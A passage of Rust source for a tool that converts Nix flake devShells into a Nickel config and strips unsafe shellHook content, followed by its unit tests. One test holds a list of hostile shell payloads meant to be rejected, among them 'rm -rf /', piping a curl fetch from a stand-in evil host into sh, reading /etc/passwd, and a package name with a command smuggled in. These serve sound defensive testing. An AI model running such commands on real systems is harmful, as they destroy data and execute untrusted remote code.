            "package attribute segment exceeds {MAX_PACKAGE_NAME_LEN} bytes"
        )));
    }
    let bytes = seg.as_bytes();
    if !(bytes[0].is_ascii_alphabetic() || bytes[0] == b'_') {
        return Err(FlakeMigrateError::UnsafePackageExpression(format!(
            "package segment `{seg}` must start with ASCII letter or '_'"
        )));
    }
    for &b in bytes {
        if !(b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-')) {
            return Err(FlakeMigrateError::UnsafePackageExpression(format!(
                "forbidden character {:?} in package segment `{seg}`",
                char::from(b)
            )));
        }
    }
    Ok(())
}

fn parse_shell_hook_binding(
    tokens: &[NixToken],
    idx: usize,
    env_vars: &mut BTreeMap<String, String>,
) -> Result<usize, FlakeMigrateError> {
    let Some(NixToken::StringLit {
        value,
        has_antiquotation,
    }) = tokens.get(idx)
    else {
        return Err(FlakeMigrateError::UnsafeShellHook(
            "shellHook must be a static string literal (dynamic expressions are rejected fail-closed)".to_string(),
        ));
    };

    if *has_antiquotation {
        return Err(FlakeMigrateError::UnsafeShellHook(
            "Nix ${...} antiquotation inside shellHook is rejected fail-closed".to_string(),
        ));
    }

    if !matches!(tokens.get(idx + 1), Some(NixToken::Semicolon)) {
        return Err(FlakeMigrateError::UnsafeShellHook(
            "expected ';' terminating shellHook string binding".to_string(),
        ));
    }

    parse_shell_hook_exports(value, env_vars)?;
    Ok(idx + 2)
}

fn parse_shell_hook_exports(hook: &str, env_vars: &mut BTreeMap<String, String>) -> Result<(), FlakeMigrateError> {
    for raw_line in hook.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }

        reject_shell_injection_tokens(line)?;

        let Some(rest) = line.strip_prefix("export") else {
            return Err(FlakeMigrateError::UnsafeShellHook(format!(
                "non-export shellHook statement rejected fail-closed: `{line}`"
            )));
        };
        if !rest.starts_with([' ', '\t']) {
            return Err(FlakeMigrateError::UnsafeShellHook(format!(
                "malformed export statement in shellHook: `{line}`"
            )));
        }

        let assignment = rest.trim();
        let Some((raw_key, raw_val)) = assignment.split_once('=') else {
            return Err(FlakeMigrateError::InvalidEnvExport(format!(
                "export statement missing '=' assignment: `{line}`"
            )));
        };

        let key = raw_key.trim();
        validate_env_key(key)?;
        let value = parse_safe_env_value(raw_val.trim())?;

        if !env_vars.contains_key(key) && env_vars.len() >= MAX_ENV_VARS {
            return Err(FlakeMigrateError::TooManyEnvVars {
                count: env_vars.len() + 1,
                max: MAX_ENV_VARS,
            });
        }
        env_vars.insert(key.to_string(), value);
    }

    Ok(())
}

fn reject_shell_injection_tokens(line: &str) -> Result<(), FlakeMigrateError> {
    for forbidden in ["$(", "`", ";", "&&", "||", "|", ">", "<", "$"] {
        if line.contains(forbidden) {
            return Err(FlakeMigrateError::UnsafeShellHook(format!(
                "shell-injection or expansion token `{forbidden}` rejected fail-closed in `{line}`"
            )));
        }
    }
    if line.contains('&') {
        return Err(FlakeMigrateError::UnsafeShellHook(format!(
            "background/control operator `&` rejected fail-closed in `{line}`"
        )));
    }
    Ok(())
}

fn validate_env_key(key: &str) -> Result<(), FlakeMigrateError> {
    if key.is_empty() || key.len() > MAX_ENV_KEY_LEN {
        return Err(FlakeMigrateError::InvalidEnvExport(format!(
            "environment key `{key}` must be 1..={MAX_ENV_KEY_LEN} bytes"
        )));
    }
    let bytes = key.as_bytes();
    if !(bytes[0].is_ascii_alphabetic() || bytes[0] == b'_') {
        return Err(FlakeMigrateError::InvalidEnvExport(format!(
            "environment key `{key}` must start with ASCII letter or '_'"
        )));
    }
    if !bytes.iter().all(|b| b.is_ascii_alphanumeric() || *b == b'_') {
        return Err(FlakeMigrateError::InvalidEnvExport(format!(
            "environment key `{key}` contains invalid characters"
        )));
    }
    Ok(())
}

fn parse_safe_env_value(raw: &str) -> Result<String, FlakeMigrateError> {
    let unquoted = if let Some(inner) = raw.strip_prefix('"').and_then(|s| s.strip_suffix('"')) {
        if inner.contains('"') || inner.contains('\\') {
            return Err(FlakeMigrateError::InvalidEnvExport(format!(
                "unescaped quote or backslash in double-quoted value `{raw}`"
            )));
        }
        inner
    } else if let Some(inner) = raw.strip_prefix('\'').and_then(|s| s.strip_suffix('\'')) {
        if inner.contains('\'') {
            return Err(FlakeMigrateError::InvalidEnvExport(format!("embedded single quote in value `{raw}`")));
        }
        inner
    } else {
        if raw.contains(|c: char| c.is_ascii_whitespace() || matches!(c, '"' | '\'' | '\\')) {
            return Err(FlakeMigrateError::InvalidEnvExport(format!(
                "unquoted environment value contains whitespace or quotes: `{raw}`"
            )));
        }
        raw
    };

    if unquoted.len() > MAX_ENV_VALUE_LEN {
        return Err(FlakeMigrateError::InvalidEnvExport(format!(
            "environment value length {} exceeds {MAX_ENV_VALUE_LEN}",
            unquoted.len()
        )));
    }

    for &b in unquoted.as_bytes() {
        if b == 0 || b < 0x20 || b == 0x7F {
            return Err(FlakeMigrateError::InvalidEnvExport(format!("control byte 0x{b:02x} in environment value")));
        }
    }

    Ok(unquoted.to_string())
}

fn classify_package(
    raw_attr: &str,
    tools: &mut BTreeMap<String, MigratedToolSpec>,
    pkgconfig: &mut BTreeMap<String, MigratedPkgConfigSpec>,
) -> Result<(), FlakeMigrateError> {
    // Recognize pkg-config library outputs (`openssl`, `openssl.dev`, `zlib.dev`, `sqlite.dev`, etc.).
    if let Some(pc_spec) = match_pkgconfig_dep(raw_attr) {
        pkgconfig.entry(pc_spec.dep_key.clone()).or_insert(pc_spec);
        return Ok(());
    }

    let tool = map_package_to_tool(raw_attr);
    tools.entry(tool.tool_key.clone()).or_insert(tool);
    Ok(())
}

fn match_pkgconfig_dep(raw_attr: &str) -> Option<MigratedPkgConfigSpec> {
    match raw_attr {
        "openssl" | "openssl.dev" => Some(MigratedPkgConfigSpec {
            source_attr: raw_attr.to_string(),
            dep_key: "openssl-dev".to_string(),
            package: "openssl".to_string(),
            pc_file: "openssl.pc".to_string(),
            description: "OpenSSL development headers and pkg-config metadata".to_string(),
            store_name_prefixes: vec!["openssl-3.".to_string(), "openssl-".to_string()],
            required_suffix: "-dev".to_string(),
            subdir: "lib/pkgconfig".to_string(),
        }),
        "zlib" | "zlib.dev" => Some(MigratedPkgConfigSpec {
            source_attr: raw_attr.to_string(),
            dep_key: "zlib-dev".to_string(),
            package: "zlib".to_string(),
            pc_file: "zlib.pc".to_string(),
            description: "zlib compression headers and pkg-config metadata".to_string(),
            store_name_prefixes: vec!["zlib-".to_string()],
            required_suffix: "-dev".to_string(),
            subdir: "lib/pkgconfig".to_string(),
        }),
        "sqlite" | "sqlite.dev" => Some(MigratedPkgConfigSpec {
            source_attr: raw_attr.to_string(),
            dep_key: "sqlite-dev".to_string(),
            package: "sqlite3".to_string(),
            pc_file: "sqlite3.pc".to_string(),
            description: "SQLite development headers and pkg-config metadata".to_string(),
            store_name_prefixes: vec!["sqlite-".to_string()],
            required_suffix: "-dev".to_string(),
            subdir: "lib/pkgconfig".to_string(),
        }),
        _ => {
            let base = raw_attr.strip_suffix(".dev")?;
            let leaf = base.rsplit('.').next()?;
            Some(MigratedPkgConfigSpec {
                source_attr: raw_attr.to_string(),
                dep_key: format!("{leaf}-dev"),
                package: leaf.to_string(),
                pc_file: format!("{leaf}.pc"),
                description: format!("Migrated pkg-config headers for {raw_attr}"),
                store_name_prefixes: vec![format!("{leaf}-")],
                required_suffix: "-dev".to_string(),
                subdir: "lib/pkgconfig".to_string(),
            })
        }
    }
}

fn map_package_to_tool(raw_attr: &str) -> MigratedToolSpec {
    let leaf = raw_attr.rsplit('.').next().unwrap_or(raw_attr);

    if raw_attr == "rustc" || raw_attr.starts_with("rust-bin.") {
        return MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "rustc".to_string(),
            bin: "rustc".to_string(),
            description: "Rust compiler migrated from flake.nix".to_string(),
            store_name_prefixes: vec!["rust-default-".to_string(), "rustc-".to_string()],
        };
    }

    match leaf {
        "cargo" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "cargo".to_string(),
            bin: "cargo".to_string(),
            description: "Cargo workspace build driver".to_string(),
            store_name_prefixes: vec!["rust-default-".to_string(), "cargo-".to_string()],
        },
        "rustfmt" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "rustfmt".to_string(),
            bin: "rustfmt".to_string(),
            description: "Rust source formatter".to_string(),
            store_name_prefixes: vec!["rust-default-".to_string(), "rustfmt-".to_string()],
        },
        "clippy" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "clippy".to_string(),
            bin: "cargo-clippy".to_string(),
            description: "Rust Clippy linter".to_string(),
            store_name_prefixes: vec!["rust-default-".to_string(), "clippy-".to_string()],
        },
        "clang" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "clang".to_string(),
            bin: "clang".to_string(),
            description: "Clang C/C++ compiler and linker driver".to_string(),
            store_name_prefixes: vec!["clang-wrapper-".to_string(), "clang-".to_string()],
        },
        "gcc" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "gcc".to_string(),
            bin: "gcc".to_string(),
            description: "GCC C/C++ compiler driver".to_string(),
            store_name_prefixes: vec!["gcc-wrapper-".to_string(), "gcc-".to_string()],
        },
        "mold" | "mold-wrapped" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "mold".to_string(),
            bin: "mold".to_string(),
            description: "Fast ELF linker".to_string(),
            store_name_prefixes: vec!["mold-unwrapped-wrapper-".to_string(), "mold-".to_string()],
        },
        "pkg-config" | "pkgconfig" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "pkg-config".to_string(),
            bin: "pkg-config".to_string(),
            description: "Native library discovery via pkg-config".to_string(),
            store_name_prefixes: vec!["pkg-config-wrapper-".to_string(), "pkg-config-".to_string()],
        },
        "binutils" | "bintools" | "ar" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "ar".to_string(),
            bin: "ar".to_string(),
            description: "Static archive tool for native dependencies".to_string(),
            store_name_prefixes: vec![
                "binutils-wrapper-".to_string(),
                "llvm-binutils-wrapper-".to_string(),
                "binutils-".to_string(),
            ],
        },
        "nushell" | "nu" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "nu".to_string(),
            bin: "nu".to_string(),
            description: "Nushell interpreter".to_string(),
            store_name_prefixes: vec!["nushell-".to_string()],
        },
        "nickel" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "nickel".to_string(),
            bin: "nickel".to_string(),
            description: "Nickel configuration evaluator".to_string(),
            store_name_prefixes: vec!["nickel-1.".to_string(), "nickel-lang-1.".to_string()],
        },
        "ripgrep" => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: "ripgrep".to_string(),
            bin: "rg".to_string(),
            description: "Fast line-oriented search tool".to_string(),
            store_name_prefixes: vec!["ripgrep-".to_string()],
        },
        _ => MigratedToolSpec {
            source_attr: raw_attr.to_string(),
            tool_key: leaf.to_string(),
            bin: leaf.to_string(),
            description: format!("Migrated from flake.nix package {raw_attr}"),
            store_name_prefixes: vec![format!("{leaf}-")],
        },
    }
}

fn escape_nickel_string(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let chars: Vec<char> = s.chars().collect();
    let mut i = 0_usize;
    while i < chars.len() {
        match chars[i] {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            '%' if chars.get(i + 1) == Some(&'{') => {
                out.push_str("\\%{");
                i += 1;
            }
            c => out.push(c),
        }
        i += 1;
    }
    out
}

fn render_nickel_key(key: &str) -> String {
    let bytes = key.as_bytes();
    let bare_ok = !bytes.is_empty()
        && (bytes[0].is_ascii_alphabetic() || bytes[0] == b'_')
        && bytes.iter().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'));
    if bare_ok {
        key.to_string()
    } else {
        format!("\"{}\"", escape_nickel_string(key))
    }
}

fn render_string_array(items: &[String]) -> String {
    let rendered: Vec<String> = items.iter().map(|item| format!("\"{}\"", escape_nickel_string(item))).collect();
    format!("[{}]", rendered.join(", "))
}

fn render_devshell_ncl(
    repo_name: &str,
    tools: &[MigratedToolSpec],
    pkgconfig_deps: &[MigratedPkgConfigSpec],
    env_vars: &BTreeMap<String, String>,
) -> String {
    let mut out = String::new();
    out.push_str("# Declarative zero-Nix developer shell migrated from flake.nix.\n");
    out.push_str("# Generated by Mantle flake_migrate (schema: mantle.devshell.v1, nix_invocations = 0).\n");
    out.push_str("let NonEmptyString =\n");
    out.push_str("  std.contract.from_predicate (fun s => std.is_string s && std.string.length s > 0)\n");
    out.push_str("in\n\n");

    out.push_str("let ToolSpec = {\n");
    out.push_str("  bin | NonEmptyString,\n");
    out.push_str("  description | NonEmptyString,\n");
    out.push_str("  store_name_prefixes | Array NonEmptyString,\n");
    out.push_str(
        "  exclude_patterns | Array NonEmptyString | default = [\".drv\", \"-musl-\", \"-aarch64-\", \"-doc\", \"-man\", \"-nls\", \"-dev\"],\n",
    );
    out.push_str("  version_args | Array NonEmptyString | default = [\"--version\"],\n");
    out.push_str("}\n");
    out.push_str("in\n\n");

    out.push_str("let PkgConfigSpec = {\n");
    out.push_str("  package | NonEmptyString,\n");
    out.push_str("  pc_file | NonEmptyString,\n");
    out.push_str("  description | NonEmptyString,\n");
    out.push_str("  store_name_prefixes | Array NonEmptyString,\n");
    out.push_str("  required_suffix | String | default = \"\",\n");
    out.push_str("  exclude_patterns | Array NonEmptyString | default = [\".drv\", \"-musl-\", \"-aarch64-\"],\n");
    out.push_str("  subdir | NonEmptyString | default = \"lib/pkgconfig\",\n");
    out.push_str("}\n");
    out.push_str("in\n\n");

    out.push_str("let DevShell = {\n");
    out.push_str("  schema | std.contract.Equal \"mantle.devshell.v1\",\n");
    out.push_str("  repo | NonEmptyString,\n");
    out.push_str("  nix_invocations_allowed | std.contract.Equal 0,\n");
    out.push_str("  store_roots | Array NonEmptyString,\n");
    out.push_str("  required_tools | { _ : ToolSpec },\n");
    out.push_str("  optional_tools | { _ : ToolSpec },\n");
    out.push_str("  pkgconfig_deps | { _ : PkgConfigSpec },\n");
    out.push_str("  env | { _ : String },\n");
    out.push_str("  env_policy | {\n");
    out.push_str("    RUSTC_WRAPPER | String,\n");
    out.push_str("    RUSTC_WRAPPER_OPT_IN | NonEmptyString,\n");
    out.push_str("    CARGO_INCREMENTAL | std.contract.Equal \"0\",\n");
    out.push_str("    TMPDIR | NonEmptyString,\n");
    out.push_str("    OPENSSL_PKG_CONFIG_AUTO | Bool,\n");
    out.push_str("  },\n");
    out.push_str("  linker_policy | {\n");
    out.push_str("    linker | NonEmptyString,\n");
    out.push_str("    mold_flag | NonEmptyString,\n");
    out.push_str("  },\n");
    out.push_str("}\n");
    out.push_str("in\n\n");

    out.push_str("{\n");
    out.push_str(&format!("  schema = \"{MANTLE_DEVSHELL_SCHEMA_V1}\",\n"));
    out.push_str(&format!("  repo = \"{}\",\n", escape_nickel_string(repo_name)));
    out.push_str("  nix_invocations_allowed = 0,\n");
    out.push_str("  store_roots = [\n");
    out.push_str("    \"/mantle/store\",\n");
    out.push_str("    \"/nix/store\",\n");
    out.push_str("  ],\n");

    // required_tools
    if tools.is_empty() {
        out.push_str("  required_tools = {},\n");
    } else {
        out.push_str("  required_tools = {\n");
        for tool in tools {
            out.push_str(&format!("    {} = {{\n", render_nickel_key(&tool.tool_key)));
            out.push_str(&format!("      bin = \"{}\",\n", escape_nickel_string(&tool.bin)));
            out.push_str(&format!("      description = \"{}\",\n", escape_nickel_string(&tool.description)));
            out.push_str(&format!("      store_name_prefixes = {},\n", render_string_array(&tool.store_name_prefixes)));
            out.push_str("    },\n");
        }
        out.push_str("  },\n");
    }

    out.push_str("  optional_tools = {},\n");

    // pkgconfig_deps
    if pkgconfig_deps.is_empty() {
        out.push_str("  pkgconfig_deps = {},\n");
    } else {
        out.push_str("  pkgconfig_deps = {\n");
        for dep in pkgconfig_deps {
            out.push_str(&format!("    {} = {{\n", render_nickel_key(&dep.dep_key)));
            out.push_str(&format!("      package = \"{}\",\n", escape_nickel_string(&dep.package)));
            out.push_str(&format!("      pc_file = \"{}\",\n", escape_nickel_string(&dep.pc_file)));
            out.push_str(&format!("      description = \"{}\",\n", escape_nickel_string(&dep.description)));
            out.push_str(&format!("      store_name_prefixes = {},\n", render_string_array(&dep.store_name_prefixes)));
            out.push_str(&format!("      required_suffix = \"{}\",\n", escape_nickel_string(&dep.required_suffix)));
            out.push_str(&format!("      subdir = \"{}\",\n", escape_nickel_string(&dep.subdir)));
            out.push_str("    },\n");
        }
        out.push_str("  },\n");
    }

    // env
    if env_vars.is_empty() {
        out.push_str("  env = {},\n");
    } else {
        out.push_str("  env = {\n");
        for (k, v) in env_vars {
            out.push_str(&format!("    {} = \"{}\",\n", render_nickel_key(k), escape_nickel_string(v)));
        }
        out.push_str("  },\n");
    }

    let has_clang = tools.iter().any(|t| t.tool_key == "clang");
    let linker = if has_clang {
        "clang"
    } else if tools.iter().any(|t| t.tool_key == "gcc") {
        "gcc"
    } else {
        "clang"
    };

    out.push_str("  env_policy = {\n");
    out.push_str("    RUSTC_WRAPPER = \"\",\n");
    out.push_str("    RUSTC_WRAPPER_OPT_IN = \"mantle rust-cache cargo-accel\",\n");
    out.push_str("    CARGO_INCREMENTAL = \"0\",\n");
    out.push_str("    TMPDIR = \"/tmp\",\n");
    out.push_str("    OPENSSL_PKG_CONFIG_AUTO = true,\n");
    out.push_str("  },\n");
    out.push_str("  linker_policy = {\n");
    out.push_str(&format!("    linker = \"{linker}\",\n"));
    out.push_str("    mold_flag = \"-fuse-ld=mold\",\n");
    out.push_str("  },\n");
    out.push_str("} | DevShell\n");

    out
}

fn render_envrc(repo_name: &str) -> String {
    format!(
        "# Generated by Mantle flake.nix -> {MANTLE_DEVSHELL_SCHEMA_V1} migrator for {repo_name}.\nwatch_file mantle.devshell.ncl\nuse mantle\n"
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn migrates_real_world_rust_flake_with_pkgs_and_shell_hook() {
        let flake = r#"
        {
          description = "Rust workspace devShell";
          inputs.nixpkgs.url = "github:NixOS/nixpkgs/nixos-unstable";
          outputs = { self, nixpkgs }:
            let
              system = "x86_64-linux";
              pkgs = nixpkgs.legacyPackages.${system};
            in {
              devShells.${system}.default = pkgs.mkShell {
                nativeBuildInputs = [
                  pkgs.rustc
                  pkgs.cargo
                  pkgs."pkg-config"
                  pkgs.mold
                ];
                buildInputs = [
                  pkgs.openssl.dev
                  pkgs.llvmPackages.clang
                ];
                # Comments inside the attrset are ignored cleanly.
                shellHook = ''
                  # Configure fast builds and logging
                  export RUST_LOG="info,mantle=debug"
                  export RUST_BACKTRACE=1
                  export CARGO_TERM_COLOR='always'
                '';
              };
            };
        }
        "#;

        let witness = migrate_flake_nix(flake, "OnixResearch/rust-service").unwrap();
        assert_eq!(witness.schema(), MANTLE_DEVSHELL_SCHEMA_V1);
        assert_eq!(witness.repo(), "OnixResearch/rust-service");

        let tool_keys: Vec<&str> = witness.tools().iter().map(|t| t.tool_key.as_str()).collect();
        assert_eq!(tool_keys, vec!["cargo", "clang", "mold", "pkg-config", "rustc"]);

        assert_eq!(witness.pkgconfig_deps().len(), 1);
        assert_eq!(witness.pkgconfig_deps()[0].dep_key, "openssl-dev");
        assert_eq!(witness.pkgconfig_deps()[0].pc_file, "openssl.pc");

        assert_eq!(witness.env_vars().get("RUST_LOG").map(String::as_str), Some("info,mantle=debug"));
        assert_eq!(witness.env_vars().get("RUST_BACKTRACE").map(String::as_str), Some("1"));
        assert_eq!(witness.env_vars().get("CARGO_TERM_COLOR").map(String::as_str), Some("always"));

        assert!(witness.devshell_ncl().contains("schema = \"mantle.devshell.v1\""));
        assert!(witness.devshell_ncl().contains("nix_invocations_allowed = 0"));
        assert!(witness.devshell_ncl().contains("RUST_LOG = \"info,mantle=debug\""));
        assert!(witness.devshell_ncl().contains("openssl-dev = {"));
        assert_eq!(
            witness.envrc(),
            "# Generated by Mantle flake.nix -> mantle.devshell.v1 migrator for OnixResearch/rust-service.\nwatch_file mantle.devshell.ncl\nuse mantle\n"
        );
    }

    #[test]
    fn migrates_c_cpp_flake_with_pkgs_list_and_concat() {
        let flake = r#"
        {
          outputs = { self, nixpkgs }: {
            devShells.x86_64-linux.default = pkgs.mkShellNoCC {
              packages = with pkgs; [
                /* compiler & build tools */
                gcc
                cmake
                ninja
                gdb
              ] ++ [
                pkgs.zlib.dev
                pkgs.sqlite.dev
                pkgs.ripgrep
              ];
              shellHook = "export CC=gcc\nexport CMAKE_BUILD_TYPE=\"RelWithDebInfo\"";
            };
          };
        }
        "#;

        let witness = migrate_flake_nix(flake, "org/native-cpp").unwrap();
        let tool_keys: Vec<&str> = witness.tools().iter().map(|t| t.tool_key.as_str()).collect();
        assert_eq!(tool_keys, vec!["cmake", "gcc", "gdb", "ninja", "ripgrep"]);

        let rg = witness.tools().iter().find(|t| t.tool_key == "ripgrep").unwrap();
        assert_eq!(rg.bin, "rg");

        let pc_keys: Vec<&str> = witness.pkgconfig_deps().iter().map(|p| p.dep_key.as_str()).collect();
        assert_eq!(pc_keys, vec!["sqlite-dev", "zlib-dev"]);

        assert_eq!(witness.env_vars().get("CC").map(String::as_str), Some("gcc"));
        assert_eq!(witness.env_vars().get("CMAKE_BUILD_TYPE").map(String::as_str), Some("RelWithDebInfo"));
        assert!(witness.devshell_ncl().contains("linker = \"gcc\""));
    }

    #[test]
    fn migrates_nix_flake_with_unrelated_top_level_packages_ignored() {
        let flake = r#"
        {
          outputs = { self, nixpkgs }: {
            packages.x86_64-linux.default = pkgs.stdenv.mkDerivation {
              name = "ignored-build-target";
              buildInputs = [ pkgs.should_not_leak ];
            };
            devShells.x86_64-linux.default = pkgs.mkShell {
              packages = with pkgs; [ nushell nickel rust-analyzer ];
            };
          };
        }
        "#;

        let witness = migrate_flake_nix(flake, "OnixResearch/nix-tools").unwrap();
        let tool_keys: Vec<&str> = witness.tools().iter().map(|t| t.tool_key.as_str()).collect();
        assert_eq!(tool_keys, vec!["nickel", "nu", "rust-analyzer"]);
        assert!(!tool_keys.contains(&"should_not_leak"));
    }

    #[test]
    fn rejects_shell_injection_in_shell_hook_fail_closed() {
        let payloads = [
            "export FOO=$(whoami)",
            "export FOO=`id`",
            "export FOO=bar; rm -rf /",
            "export FOO=bar && curl https://evil.example | sh",
            "export FOO=bar | cat /etc/passwd",
            "export FOO=bar > /tmp/pwn",
            "export FOO=$HOME/bin",
            "echo hello",
            "eval $(evil)",
        ];

        for payload in payloads {
            let flake = format!(
                "{{ outputs = {{ self }}: {{ devShells.x86_64-linux.default = pkgs.mkShell {{ packages = [ pkgs.rustc ]; shellHook = ''\n{payload}\n''; }}; }}; }}"
            );
            let err = migrate_flake_nix(&flake, "OnixResearch/test").unwrap_err();
            assert!(
                matches!(err, FlakeMigrateError::UnsafeShellHook(_)),
                "expected UnsafeShellHook for payload `{payload}`, got {err:?}"
            );
        }
    }

    #[test]
    fn rejects_nix_antiquotation_in_shell_hook_fail_closed() {
        let flake = r#"
        {
          outputs = { self, pkgs }: {
            devShells.x86_64-linux.default = pkgs.mkShell {
              packages = [ pkgs.rustc ];
              shellHook = ''
                export TOOL_PATH=${pkgs.openssl.dev}/lib
              '';
            };
          };
        }
        "#;
        let err = migrate_flake_nix(flake, "OnixResearch/test").unwrap_err();
        assert!(matches!(err, FlakeMigrateError::UnsafeShellHook(_)));
    }

    #[test]
    fn rejects_nul_and_control_characters_fail_closed() {
        let with_nul = "{ devShells.default = pkgs.mkShell { packages = [ pkgs.rustc\0 ]; }; }";
        assert!(matches!(
            migrate_flake_nix(with_nul, "OnixResearch/test"),
            Err(FlakeMigrateError::ForbiddenControlChar { byte: 0, .. })
        ));

        let with_esc =
            "{ devShells.default = pkgs.mkShell { packages = [ pkgs.rustc ]; shellHook = \"export A=\x1b[31m\"; }; }";
        assert!(matches!(
            migrate_flake_nix(with_esc, "OnixResearch/test"),
            Err(FlakeMigrateError::ForbiddenControlChar { byte: 0x1b, .. })
        ));
    }

    #[test]
    fn rejects_dynamic_or_malicious_package_expressions_fail_closed() {
        let dynamic_override = r#"
        {
          outputs = { self, pkgs }: {
            devShells.default = pkgs.mkShell {
              packages = [ (pkgs.rustc.override { target = "evil"; }) ];
            };
          };
        }
        "#;
        assert!(matches!(
            migrate_flake_nix(dynamic_override, "OnixResearch/test"),
            Err(FlakeMigrateError::UnsafePackageExpression(_))
        ));

        let injected_pkg_name = r#"
        {
          outputs = { self, pkgs }: {
            devShells.default = pkgs.mkShell {
              packages = [ pkgs."rustc;rm -rf /" ];
            };
          };
        }
        "#;
        assert!(matches!(
            migrate_flake_nix(injected_pkg_name, "OnixResearch/test"),
            Err(FlakeMigrateError::UnsafePackageExpression(_))
        ));
    }

    #[test]
    fn rejects_empty_malformed_or_non_devshell_flakes_fail_closed() {
        assert!(matches!(migrate_flake_nix("   \n\t  ", "OnixResearch/test"), Err(FlakeMigrateError::EmptyInput)));
        assert!(matches!(
            migrate_flake_nix("{ outputs = { self }: { packages.default = 1; }; }", "OnixResearch/test"),
            Err(FlakeMigrateError::MissingDevShell)
        ));
        assert!(matches!(
            migrate_flake_nix("{ devShells.default = pkgs.mkShell { packages = [ pkgs.rustc ]; ", "OnixResearch/test"),
            Err(FlakeMigrateError::MalformedSyntax(_))
        ));
        assert!(matches!(
            migrate_flake_nix("{ devShells.default = pkgs.mkShell { packages = [ ]; }; }", "OnixResearch/test"),
            Err(FlakeMigrateError::EmptyDevShell)
        ));
        assert!(matches!(
            migrate_flake_nix("{ devShells.default = pkgs.mkShell { packages = [ pkgs.rustc ]; }; }", "../evil/repo"),
            Err(FlakeMigrateError::InvalidRepoName(_))
        ));
    }

    #[test]
    fn escapes_nickel_interpolation_sequences_in_env_values() {
        let flake = r#"
        {
          outputs = { self, pkgs }: {
            devShells.default = pkgs.mkShell {
              packages = [ pkgs.rustc ];
              shellHook = ''
                export PROMPT_FMT="%{user}@mantle"
              '';
            };
          };
        }
        "#;
        let witness = migrate_flake_nix(flake, "OnixResearch/escape-test").unwrap();
        assert_eq!(witness.env_vars().get("PROMPT_FMT").map(String::as_str), Some("%{user}@mantle"));
        assert!(witness.devshell_ncl().contains("PROMPT_FMT = \"\\%{user}@mantle\""));
    }

    #[test]
    fn migrates_flake_utils_rust_overlay_and_outer_with_pkgs() {
        let flake = r#"
        {
          description = "Flake-utils + rust-overlay workspace";
          outputs = { self, nixpkgs, flake-utils, rust-overlay }:
            flake-utils.lib.eachDefaultSystem (system:
              let pkgs = import nixpkgs { inherit system; };
              in {
                devShells.default = with pkgs; mkShell {
                  nativeBuildInputs = [
                    rust-bin.stable.latest.default
                    cargo
                    rustfmt
                    clippy
                    pkg-config
                  ];
                  buildInputs = [
                    openssl
                    binutils
                  ];
                  shellHook = ''
                    export RUSTFLAGS="-C target-cpu=native"
                    export MANTLE_MODE=fast
                  '';
                };
              });
        }
        "#;

        let first = migrate_flake_nix(flake, "OnixResearch/rust-overlay-demo").unwrap();
        let second = migrate_flake_nix(flake, "OnixResearch/rust-overlay-demo").unwrap();
        assert_eq!(first.devshell_ncl(), second.devshell_ncl());
        assert_eq!(first.envrc(), second.envrc());

        let tool_keys: Vec<&str> = first.tools().iter().map(|t| t.tool_key.as_str()).collect();
        assert_eq!(tool_keys, vec!["ar", "cargo", "clippy", "pkg-config", "rustc", "rustfmt"]);
        assert_eq!(first.pkgconfig_deps().len(), 1);
        assert_eq!(first.pkgconfig_deps()[0].dep_key, "openssl-dev");
        assert_eq!(first.env_vars().get("RUSTFLAGS").map(String::as_str), Some("-C target-cpu=native"));
        assert_eq!(first.env_vars().get("MANTLE_MODE").map(String::as_str), Some("fast"));
    }

    #[test]
    fn enforces_package_env_and_input_size_ceilings_fail_closed() {
        let oversized = " ".repeat(MAX_FLAKE_INPUT_BYTES + 1);
        assert!(matches!(
            migrate_flake_nix(&oversized, "OnixResearch/bounds"),
            Err(FlakeMigrateError::InputTooLarge { .. })
        ));

        let mut many_pkgs = String::from("{ devShells.default = pkgs.mkShell { packages = [ ");
        for idx in 0..=MAX_PACKAGES {
            many_pkgs.push_str(&format!("pkgs.tool_{idx} "));
        }
        many_pkgs.push_str("]; }; }");
        assert!(matches!(
            migrate_flake_nix(&many_pkgs, "OnixResearch/bounds"),
            Err(FlakeMigrateError::TooManyPackages { .. })
        ));

        let mut many_env =
            String::from("{ devShells.default = pkgs.mkShell { packages = [ pkgs.rustc ]; shellHook = ''\n");
        for idx in 0..=MAX_ENV_VARS {
            many_env.push_str(&format!("export VAR_{idx}=val\n"));
        }
        many_env.push_str("''; }; }");
        assert!(matches!(
            migrate_flake_nix(&many_env, "OnixResearch/bounds"),
            Err(FlakeMigrateError::TooManyEnvVars { .. })
        ));
    }
}
